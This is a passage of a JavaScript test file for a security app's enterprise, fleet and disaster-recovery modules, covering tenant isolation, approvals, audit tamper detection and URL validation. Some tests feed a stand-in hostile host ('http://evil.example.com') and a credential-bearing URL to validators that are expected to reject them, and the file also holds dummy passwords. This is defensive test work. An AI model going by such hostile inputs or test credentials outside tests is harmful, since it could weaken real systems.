  check("enterprise: tenant policy blocks export",
    !store.authorize("carol", orgA.id, "findings:export").allowed);
  store.setPolicy("alice", orgA.id,
    { ...pol, exportAllowed: true }, t0);
  threw = "";
  try {
    store.setPolicy("alice", orgA.id,
      { ...pol, retentionDays: 0 }, t0);
  } catch (e) { threw = e.message; }
  check("enterprise: invalid policy rejected centrally", threw !== "");
  // Restricted/confidential project ABAC + evidence isolation.
  const proj = store.createProject("alice", orgA.id, "Secret",
    { restricted: true, classification: "confidential" }, t0);
  const ev = store.addRecord("alice", orgA.id,
    { kind: "evidence", title: "evidence-1", projectId: proj.id,
      classification: "confidential" }, t0);
  threw = "";
  try { store.getRecord("dave", orgA.id, ev.id, t0); }
  catch (e) { threw = e.message; }
  check("enterprise: restricted confidential evidence isolated",
    threw !== "");
  store.addProjectMember("alice", proj.id, "carol", t0);
  check("enterprise: project member analyst can view evidence",
    store.getRecord("carol", orgA.id, ev.id, t0).id === ev.id);
  // Teams/workspaces.
  const ws = store.createWorkspace("alice", orgA.id, "WS1", t0);
  const team = store.createTeam("alice", orgA.id, "Blue", t0);
  store.addTeamMember("alice", team.id, "carol", t0);
  threw = "";
  try { store.addTeamMember("alice", team.id, "bob", t0); }
  catch (e) { threw = e.message; }
  check("enterprise: team/workspace + cross-tenant member blocked",
    ws.orgId === orgA.id && threw !== "");
  // Cache isolation + shared read-only.
  store.cacheSet(orgA.id, "k", "A-value");
  store.cacheSet(orgB.id, "k", "B-value");
  check("enterprise: cache isolation by tenant prefix",
    store.cacheGet("carol", orgA.id, "k", t0) === "A-value"
    && store.cacheGet("bob", orgB.id, "k", t0) === "B-value");
  threw = "";
  try {
    store.putShared("alice", { id: "x", kind: "rule-pack",
      name: "x", version: "1", readOnly: true }, t0);
  } catch (e) { threw = e.message; }
  check("enterprise: shared resources read-only for tenants",
    threw !== "" && store.listShared("carol", orgA.id, t0)
      .every((s) => s.readOnly));
  // Suspension/revocation + session invalidation hook.
  const revoked = [];
  store.onAccessRevoked = (u) => revoked.push(u);
  store.suspendMember("alice", orgA.id, "dave", true, t0);
  check("enterprise: suspension blocks + revokes sessions (hook)",
    !store.authorize("dave", orgA.id, "org:view").allowed
    && revoked.includes("dave"));
  store.suspendMember("alice", orgA.id, "dave", false, t0);
  // Job tenant context: revocation after queueing blocks run.
  const ctx = store.createJobContext("carol", orgA.id,
    undefined, t0);
  check("enterprise: job context runs while member",
    store.runJob(ctx, "scans:run", () => 42, t0) === 42);
  store.removeMember("alice", orgA.id, "carol", t0);
  threw = "";
  try { store.runJob(ctx, "scans:run", () => 42, t0); }
  catch (e) { threw = e.message; }
  check("enterprise: job isolation after membership removal",
    threw !== "" && revoked.includes("carol"));
  // Re-join carol for governance tests.
  store.acceptInvitation("carol", store.invite("alice", orgA.id,
    "carol", "security-analyst", 72, t0).token, t0);
  // Access review + dormant + approval SoD + break-glass expiry.
  const review = store.createAccessReview("alice", orgA.id,
    false, t0);
  check("enterprise: access review snapshots members",
    review.items.length >= 4 && review.status === "open");
  store.decideReviewItem("alice", review.id, "erin", "revoked", t0);
  check("enterprise: review revoke removes membership",
    !store.member(orgA.id, "erin"));
  check("enterprise: dormant detection from last-active",
    store.dormantMembers("alice", orgA.id, 30,
      t0 + 40 * 86400_000).length >= 1
    && store.dormantMembers("alice", orgA.id, 30, t0).length === 0);
  const appr = store.requestApproval("carol", orgA.id,
    { kind: "role-grant", targetUsername: "carol",
      role: "security-manager", reason: "promotion" }, t0);
  threw = "";
  try { store.decideApproval("carol", appr.id, true, t0); }
  catch (e) { threw = e.message; }
  check("enterprise: separation of duties on approval",
    threw.includes("separation-of-duties"));
  store.decideApproval("alice", appr.id, true, t0);
  check("enterprise: approved role grant applies",
    store.member(orgA.id, "carol").role === "security-manager");
  const bg = store.requestBreakGlass("dave", orgA.id,
    ["findings:export"], "incident", t0);
  check("enterprise: break-glass not active before approval",
    !store.authorize("dave", orgA.id, "findings:export",
      { nowMs: t0 }).allowed);
  store.decideApproval("alice", bg.id, true, t0);
  check("enterprise: break-glass active then auto-expires",
    store.authorize("dave", orgA.id, "findings:export",
      { nowMs: t0 }).allowed
    && !store.authorize("dave", orgA.id, "findings:export",
      { nowMs: t0 + 5 * 3600_000 }).allowed
    && store.purgeExpiredGrants(t0 + 5 * 3600_000) === 1);
  // Rate limiting.
  const orgC = store.createOrganization("henry", "Org C", t0);
  store.setPolicy("henry", orgC.id,
    { ...orgC.policy, rateLimitPerMinute: 2 }, t0);
  store.listRecords("henry", orgC.id, {}, t0);
  store.listRecords("henry", orgC.id, {}, t0);
  threw = "";
  try { store.listRecords("henry", orgC.id, {}, t0); }
  catch (e) { threw = e.message; }
  check("enterprise: rate limit enforced",
    threw === "rate-limit-exceeded");
  // Audit integrity + no secrets + authorized export only.
  check("enterprise: audit hash chain valid",
    store.verifyAuditChain());
  const tampered = EnterpriseStore.deserialize(store.serialize());
  tampered.audit[0].actor = "mallory";
  check("enterprise: audit tamper detected",
    !tampered.verifyAuditChain());
  check("enterprise: audit contains no secrets/tokens",
    !JSON.stringify(store.audit).includes(inv.token)
    && !JSON.stringify(store.audit).includes("hunter2"));
  threw = "";
  try { store.exportAudit("dave", orgA.id, t0); }
  catch (e) { threw = e.message; }
  check("enterprise: audit export authorization",
    threw !== "" && store.exportAudit("frank", orgA.id, t0).length > 0);
  // Migration / backward compat / personal mode untouched.
  const restored = EnterpriseStore.deserialize(store.serialize());
  check("enterprise: serialize/deserialize round-trip",
    restored.organizations.length === store.organizations.length
    && restored.verifyAuditChain());
  const legacy = EnterpriseStore.deserialize(
    JSON.stringify({ organizations: [{ id: "org-x",
      name: "Legacy", createdBy: "alice", createdAt: "2026-01-01" }] }));
  check("enterprise: legacy migration fills policy defaults",
    legacy.organizations[0].policy.retentionDays === 365);
  check("enterprise: corrupt state -> empty, no crash",
    EnterpriseStore.deserialize("{bad").organizations.length === 0);
  check("enterprise: membership history recorded",
    store.membershipHistory.some((h) => h.event === "joined")
    && store.membershipHistory.some((h) => h.event === "removed"));
  // Phase 25 identity integration: actor from real session.
  const idStore = new IdentityStore({ iterations: 1000 });
  await idStore.enableIdentity("alice", "correct-horse-1", t0);
  const login = await idStore.login("alice", "correct-horse-1",
    { nowMs: t0 });
  check("enterprise: actor resolved from Phase 25 session",
    resolveActor(idStore, login.token, t0) === "alice");
  threw = "";
  try { resolveActor(idStore, "forged-token", t0); }
  catch (e) { threw = e.message; }
  check("enterprise: forged session rejected",
    threw === "invalid-session");
  const entSrc = readFileSync(
    new URL("./src/enterprise.ts", import.meta.url), "utf8");
  check("enterprise: no network/SSO claims in module",
    !/fetch\(|XMLHttpRequest/.test(entSrc)
    && entSrc.includes("No SSO/OIDC/SAML is claimed"));
}

// Phase 36 fleet client: URL safety, summary, mocked server flow.
{
  check("fleet: https url accepted",
    validateServerUrl("https://safephone.example.com/")
      === "https://safephone.example.com");
  check("fleet: localhost http accepted",
    validateServerUrl("http://127.0.0.1:8787")
      === "http://127.0.0.1:8787");
  let threw = "";
  try { validateServerUrl("http://evil.example.com"); }
  catch (e) { threw = e.message; }
  check("fleet: remote plain http refused", threw.includes("https"));
  threw = "";
  try { validateServerUrl("https://user:pass@example.com"); }
  catch (e) { threw = e.message; }
  check("fleet: credentials in url refused", threw.includes("credentials"));
  const now = Date.parse("2026-12-23T00:00:00Z");
  const summary = summarizeFleet([{ id: "o1" }], [
    { id: "d1", status: "active", lastSeenAt: "2026-12-22T00:00:00Z" },
    { id: "d2", status: "active", lastSeenAt: "2026-12-01T00:00:00Z" },
    { id: "d3", status: "revoked", lastSeenAt: null },
  ], [{ status: "queued" }, { status: "succeeded" }], "2.0.0", now);
  check("fleet: summary counts real records",
    summary.devices === 3 && summary.activeDevices === 2
    && summary.staleDevices === 1 && summary.queuedJobs === 1);
  check("fleet: honest limitations stated",
    FLEET_LIMITATIONS.includes("no simulated fleet data"));
  const calls = [];
  const mockFetch = async (url, init) => {
    calls.push(url);
    const json = url.endsWith("/health") ? { status: "ok", version: "2.0.0" }
      : url.endsWith("/api/auth/login") ? { token: "tok" }
      : url.endsWith("/api/orgs") ? { organizations: [{ id: "o1", name: "A" }] }
      : { devices: [] };
    return { ok: true, status: 200, json: async () => json };
  };
  const client = new FleetClient("https://safephone.example.com", mockFetch);
  check("fleet: disconnected before login", !client.connected);
  await client.login("admin", "password-123");
  check("fleet: login connects with in-memory token", client.connected);
  check("fleet: organizations fetched from server",
    (await client.organizations()).length === 1);
  client.disconnect();
  check("fleet: disconnect clears token", !client.connected);
}


// Phase 37 disaster recovery: risk register, summary, offline queue,
// DR client with mocked server. No fabricated uptime/RPO/RTO.
{
  check("dr: risk register covers 14 scenarios",
    RISK_REGISTER.length === 14 &&
    RISK_REGISTER.every((r) => r.mitigation && r.recovery));
  check("dr: service catalog has critical + offline behavior",
    SERVICE_CATALOG.some((s) => s.criticality === "critical") &&
    SERVICE_CATALOG.every((s) => s.offlineBehavior));
  check("dr: limitations honest (no HA/PITR/object-lock claim)",
    DR_LIMITATIONS.includes("no multi-node high availability") &&
    DR_LIMITATIONS.includes("no point-in-time recovery") &&
    DR_LIMITATIONS.includes("does not enforce object-lock"));
  check("dr: url validation parity with fleet",
    validateDrServerUrl("https://safephone.example.com/")
      === validateServerUrl("https://safephone.example.com/"));
  let threw = "";
  try { validateDrServerUrl("http://evil.example.com"); }
  catch (e) { threw = e.message; }
  check("dr: remote plain http refused", threw.includes("https"));

  const now = Date.parse("2026-12-23T12:00:00Z");
  const empty = summarizeDr([], [], now, {});
  check("dr: empty state fabricates nothing",
    empty.backups === 0 && empty.measuredRtoMs === null &&
    empty.measuredRpoHours === null &&
    empty.readiness.every((r) => !r.ok || r.check.includes("integrity") === false));
  const summary = summarizeDr([
    { file: "b1", createdAt: "2026-12-23T11:00:00Z", bytes: 10,
      encrypted: true },
    { file: "b2", createdAt: "2026-12-22T11:00:00Z", bytes: 10,
      encrypted: true },
    { file: "b3", createdAt: "2026-12-23T11:30:00Z", bytes: 10,
      encrypted: false, status: "failed" },
  ], [
    { kind: "drill.restore", status: "succeeded", durationMs: 120,
      createdAt: "2026-12-23T10:00:00Z" },
    { kind: "drill.restore", status: "succeeded", durationMs: 300,
      createdAt: "2026-12-23T10:30:00Z" },
    { kind: "drill.restore", status: "failed", durationMs: 9999,
      createdAt: "2026-12-23T10:45:00Z" },
  ], now, { integrityOk: true, auditOk: true,
    schedulerEnabled: true, offsiteConfigured: false });
  check("dr: summary counts only succeeded backups",
    summary.backups === 2 && summary.encryptedBackups === 2);
  check("dr: measured RTO is slowest successful drill",
    summary.measuredRtoMs === 300 && summary.successfulDrills === 2);
  check("dr: measured RPO bound is latest backup age",
    summary.measuredRpoHours === 1);
  check("dr: readiness flags missing offsite honestly",
    summary.readiness.find((r) => r.check.includes("Offsite")).ok === false);

  // offline pending queue: dedup, failure kept, conflict kept
  let stored = [];
  const queue = new PendingSyncQueue({
    load: () => stored, save: (items) => { stored = items; },
  });
  queue.enqueue("scan-result", { score: 80 }, "k1");
  queue.enqueue("scan-result", { score: 80 }, "k1");
  queue.enqueue("scan-result", { score: 60 }, "k2");
  check("dr: queue deduplicates by idempotency key", queue.size === 2);
  const failedFlush = await queue.flush(async () => {
    throw new Error("offline");
  });
  check("dr: failed flush keeps every item (never discarded)",
    failedFlush.remaining === 2 && queue.list()[0].attempts === 1);
  const conflictFlush = await queue.flush(async () => ({
    acceptedKeys: ["k2"], conflictKeys: ["k1"],
  }));
  check("dr: conflict kept for review, accepted removed",
    conflictFlush.sent === 1 && conflictFlush.conflicts === 1 &&
    queue.size === 1 && queue.list()[0].conflict === true);
  const queue2 = new PendingSyncQueue({
    load: () => stored, save: (items) => { stored = items; },
  });
  check("dr: queue persists across restart", queue2.size === 1);

  // DR client mocked flow
  const calls = [];
  const mockFetch = async (url) => {
    calls.push(url);
    const json = url.endsWith("/api/auth/login") ? { token: "tok" }
      : url.endsWith("/api/admin/bcdr")
        ? { summary: { backups: 1 }, architecture: {} }
      : url.endsWith("/api/admin/bcdr/drill")
        ? { ok: true, durationMs: 42 }
        : {};
    return { ok: true, status: 200, json: async () => json };
  };
  const client = new DrClient("https://safephone.example.com", mockFetch);
  check("dr: disconnected before login, no network on construct",
    !client.connected && calls.length === 0);
  await client.login("admin", "password-123");
  check("dr: login connects with in-memory token", client.connected);
  check("dr: status fetched from server",
    (await client.status()).summary.backups === 1);
  check("dr: drill action reaches server",
    (await client.runDrill()).durationMs === 42);
  client.disconnect();
  check("dr: disconnect clears token", !client.connected);
  const drSrc = readFileSync(
    new URL("./src/dr.ts", import.meta.url), "utf8");
  check("dr: no fake uptime percentage in module",
    !/uptimePercent|availabilityPercent|99\.9/.test(drSrc));
}


console.log(`\n${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
